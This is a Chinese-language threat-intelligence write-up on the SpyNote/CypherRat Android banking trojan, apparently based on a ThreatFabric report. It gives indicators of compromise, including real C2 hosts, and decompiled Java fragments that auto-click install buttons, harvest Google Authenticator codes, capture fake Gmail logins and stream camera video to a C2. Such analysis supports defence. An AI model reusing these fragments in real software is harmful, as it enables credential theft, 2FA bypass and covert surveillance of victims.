# [事件] CypherRAT分支伪装金融机构应用诱导开启无障碍与通知监听自动点击安装按钮防卸载案

* **攻击类型**：Android 间谍软件与金融远程控制木马（Spyware / RAT / Banking Malware）/ 高危权限诱导（无障碍服务）+ 无障碍自动点击安装/更新与防卸载对抗 + 2FA 动态口令与社交凭据窃取
* **活跃时间与地区**：2021 年 8 月至 2022 年 10 月作者通过 Telegram 频道与 Sellix 加密货币支付平台售卖 `CypherRat`（累计超 80 名客户）；2022 年 10 月源码在 GitHub 泄密开源后在野样本暴增，2022 年 Q4 起（自 2022 年 10 月起）ThreatFabric 捕获超 1,100 个 `SpyNote`/`CypherRat` 样本（追平 2020 年首版测试期全年样本总量）；2023 年 1 月 5 日由 ThreatFabric 公开披露 · 覆盖欧洲、中东和北非（MENA）、美洲与亚太（APAC）等全球范围。
* **涉事软件与样本**：
  * **恶意家族**：SpyNote（别名 SpyMax），金融靶向变种 SpyNote.C / CypherRat（原作者随后转向开发付费替代项目 CraxsRat）
  * **伪装应用、包名与 SHA-256 哈希**：
    * 金融应用伪装：
      * `HSBC UK Mobile Banking`（包名 `com.employ.mb`，SHA-256：`6f606bc5004af2b90b66d6e6e4f29f35a3b4a31dc6974b55434b3c53d70584a4`）
      * `Deutsche Bank Mobile`（包名 `com.reporting.efficiency`，SHA-256：`114fa822d7a96169c9cd48303f7fbd1af94f57cb46fec576d91ccea11bc5d974`）
      * `BurlaNubank`（包名 `com.appser.verapp`，SHA-256：`34d70ce1e9eeafdc225abbfa84c24454986a47ca7a41431c38ca16e612d3f818`）
      * `Kotak Bank`（包名 `splash.app.main`，SHA-256：`bd172dbb47a95e7abc3ce76118bf6cd3f742d7c932ec8801cd553509f31eca8e`）
      * `Bank of America Confirmation`（包名 `yps.eton.application`，SHA-256：`2e1c68c3e785679c04d915eb2f960ef5e7ef3294a423e1835aa06e0254812c7a`）
    * 通用应用与系统服务伪装：
      * `CypherRat`（包名 `com.appser.verapp`，SHA-256：`4779c469c50d157d2140d39fc9b034c931b5224e886bcb60024687fe4022063e`；另有 `splash.app.main` 样本，SHA-256：`0dcd025c20d7f5e4b503d40034b5d4b8cf2661df235bcfc7f6e672307650a62f`）
      * `Virtual SimCard`（包名 `cobi0jbpm.apvy8vjjvpser.verapchvvhbjbjq`，SHA-256：`a2a95cfccb8fbe557f605b8a47dad901d3a25f8cdae7f0beee133f60b924c45a`）
      * `Current Activity`（包名 `com.willme.topactivity`，SHA-256：`bade089b4dfdea057132551deb997ba8a25c4d1ced32f78975239c73241181f4`）
      * `Conversations_`（包名 `com.appser.verapp`，SHA-256：`bf4e003360cb2024dfaa46a79bf05f667d300f2bcd0765b9a12500201b9519a7`）
      * `Play Store`（包名 `com.warned.moon`，SHA-256：`7f3b84a0fa394b66422fddf729d7f9ba3000f4dcdcd61eb394005462264595fb`）
      * `Sistem Bildirimleri`（系统通知，包名 `com.marble.physicians`，SHA-256：`08463529d7d681246a0dd1d24a59fa50d354568f04673642bb44cc613a824be9`）
      * `Google Play Protect`（SpyNote.A，包名 `cmf0.c3b5bm90zq.patch`，SHA-256：`71ec22035d5499a89dad13911cc84d17c9021ba40f241702c31dce443ee3d8c4`）
      * 报告同时提及仿冒 WhatsApp、Facebook、Google Play 以及壁纸、效率工具与游戏类应用
  * **C2 服务器与端口**：`bizebiz.myftp.org:6378`、`adnankara1.ddns.net:7771`、`silent911-44688.portmap.io:44688`、`154.211.96.78:8088`、`159.203.126.35:22526`
  * **交易与泄露渠道**：Telegram 频道、Sellix 加密货币支付平台、GitHub 开源泄露仓库
  * **高危权限与 API**：无障碍服务（Accessibility Service）、`Camera` API 视频录制、`MediaProjection` 屏幕捕获、`LocationManager`（GPS 与网络定位）、短信拦截、通话录音与键盘记录

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：接触与引流（多元银行与系统商店应用仿冒）

* **行为序列与强迫交互**：
  1. 威胁行为者利用泄露并开源的 `CypherRat`（`SpyNote.C` 分支）代码构建定制 APK，借助知名商业银行（如汇丰银行 HSBC、德意志银行 Deutsche Bank、Kotak Bank、Nubank、美国银行等）及高频应用（WhatsApp、Facebook、Google Play Store、系统通知 `Sistem Bildirimleri`）的品牌名称与图标制作高仿安装包。
  2. 部分共用同一 C2 主机的协同行动还会同时投放壁纸、效率工具、游戏或虚拟 SIM 卡等通用伪装应用，扩大端侧触达面。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

![阶段 1 实景（报告原图）：ThreatFabric 披露的 SpyNote.C / CypherRat 通用及系统服务伪装活动样本清单（含 Play Store、Sistem Bildirimleri 与 CypherRat）](../../../../assets/report_screenshots/p1_perm/www-threatfabric-com-8211395d87_c023fdf9.png)

#### 阶段 2：诱导进入与下载/侧载（第三方渠道分发加壳样本）

* **行为序列与强迫交互**：
  1. 受害者通过钓鱼及非官方渠道获取并侧载安装上述伪装应用 APK。
  2. 新近版本的 SpyNote 普遍采用字符串混淆与商业加壳器（Commercial Packers）对抗静态分析与安全检测。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 3：端内强迫交互与权限授权 / 凭据输入（无障碍授权与仿冒社交登录页）

* **行为序列与强迫交互**：
  1. 应用运行后向受害者申请无障碍服务（Accessibility Service）及录音、相机、定位、短信等一系列高危权限。
  2. 当攻击者下发指令时，木马在端侧加载自定义布局的伪造网页/登录页面（如 `layout:glogin`），高度仿冒 Gmail 与 Facebook 登录界面，诱导受害者输入社交账号邮箱与密码，并在校验输入长度不符合规范时弹出错误提示框要求重填。
* **真实诱骗原话 / 界面文案**：

> **【假 Gmail/Facebook 登录页校验弹窗原话】**
> * `"Please Check Your Email/Password."`（请检查您的邮箱/密码。）
> * `"Password Must At least 8 characters."`（密码长度必须至少为 8 个字符。）

#### 阶段 4：窃密、盗刷与收割（2FA 口令截取、摄像头窃视与键盘记录）

* **行为序列与强迫交互**：
  1. **无障碍截取 Google Authenticator 2FA 口令**：持续监控包名 `com.google.android.apps.authenticator2`，通过无障碍遍历 `android.view.ViewGroup` 节点文本拼接各账户标签与动态口令，回传至 C2 服务器，绕过银行及在线账户的双因素认证保护。
  2. **无障碍键盘记录与社交凭据回传**：利用无障碍服务监听用户输入窃取网银登录凭据；伪造 Gmail/Facebook 登录页面捕获的账号密码经 Base64 编码后发往硬编码 C2 主机（如 `adnankara1.ddns.net:7771`）。
  3. **多维隐私监控**：调用 `Camera` API 实时录制摄像头视频直传 C2 Socket；通过 `LocationManager` 持续追踪 GPS 与网络定位，调用 `MediaProjection` 截取屏幕内容，并拦截 SMS 短信与通话记录。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 5：防卸载与自动点击静默安装对抗

* **行为序列与强迫交互**：
  1. 获权后的 SpyNote/CypherRat 利用无障碍服务阻止用户卸载自身，使其极难被手动移除。
  2. 在系统弹出应用安装、更新或确认窗口时，木马自动检索 `android.widget.Button` 节点文本，若匹配多语种确认词汇（中文「安装」「完成」「确定」、英文 `install`/`done` 或阿拉伯语 `تثبيت`），无需用户任何手动确认即自动调用 `performAction(16)` 模拟点击，完成自身版本更新或第三方恶意软件安装。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **无障碍自动点击系统安装/更新按钮（多语言按钮匹配）**：
```java
// click 'install' button via A11y
if ("android.widget.Button".equals(accessibilityNodeInfo0.getClassName())) {
    String s = accessibilityNodeInfo0.getText().toString();
    if (!TextUtils.isEmpty(s) && (("安装".equals(s)) || ("install".equals(s.toLowerCase())) || ("done".equals(s.toLowerCase())) || ("完成".equals(s)) || ("\u062A\u062B\u0628\u064A\u062A".equals(s)) || ("确定".equals(s)))) {
        accessibilityNodeInfo0.performAction(16);
        return true;
    }
}
```
* **无障碍提取 Google Authenticator 2FA 动态口令（`com.google.android.apps.authenticator2`）**：
```java
packagename = "com.google.android.apps.authenticator2"
Iterator iterator0 = utils.findNodeWithClass(accessibilityEvent0.getSource(), "android.view.ViewGroup").iterator();
AccessibilityNodeInfo accessibilityNodeInfo1 = accessibilityNodeInfo0.getChild(v);
s1 = s1 + accessibilityNodeInfo1.getText().toString() + "-";
arr_s = s1.split("-");
...
shared.log(utils.ssss, "Google Authenticator<" + arr_s[v] + "<" + arr_s[v + 1].getBytes());
```
* **伪造 Gmail / Facebook 登录页窃取凭据（`social_creds` 类）**：
```java
// show fake Gmail for Facebook layout
social_creds.this.setContentView(0x7F070001);
// layout:glogin
// set callbacks to handle clicks
social_creds.this.findViewById(0x7F050031).setOnClickListener(singimallisten); // id:sinbtn
social_creds.this.findViewById(0x7F050023).setOnClickListener(lrnmor); // id:lrnmor
social_creds.this.findViewById(0x7F050016).setOnClickListener(Recovergmal); // id:gmailforgtpass
// callback to extract user and password
this.singimallisten = new View.OnClickListener() {
    public void onClick(View view0) {
        String usrgmail = (social_creds.this.findViewById(0x7F050043)).getText().toString(); // id:usrgmail
        String passgmal = (social_creds.this.findViewById(0x7F05002C)).getText().toString(); // id:passgmal
        if (usrgmail.length() <= 3) {
            cmd_receiver.showToast("Please Check Your Email/Password.");
            return;
        }
        if (passgmal.length() < 8) {
            cmd_receiver.showToast("Password Must At least 8 characters.");
            return;
        }
        shared.log(ddddd.ssss, "Gmail<" + s + "<" + s1.getBytes());
        social_creds.this.done = true;
        social_creds.this.finish();
    }
};
```
* **摄像头静默视频流传输（`camera_stream`）**：
```java
camera_stream.camera = Camera.open(Integer.valueOf(this.vul[0]).intValue());
...
InetSocketAddress inetSocketAddress0 = new InetSocketAddress(InetAddress.getByName(addr), v);
camera_stream.socket.connect(inetSocketAddress0, 60000);
...
Camera.Parameters params = camera_stream.camera.getParameters();
camera_stream.camera.startPreview();
```
* **Base64 混淆的 C2 配置静态初始化块**：
```java
static {
    AccessibilityService.key = const.encryp("bW1tbTE="); // mmmm1
    AccessibilityService.c = "K";
    AccessibilityService.d = "dGV4dA=="; // text
    AccessibilityService.e = "ZGV2ZWxvcA=="; // develop
    AccessibilityService.host = "YWRuYW5rYXJhMS5kZG5zLm5ldA=="; // adnankara1.ddns.net
    AccessibilityService.port = "Nzc3MQ=="; // 7771
}
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [SpyNote: Spyware with RAT capabilities targeting Financial Institutions](https://www.threatfabric.com/blogs/spynote-rat-targeting-financial-institutions)
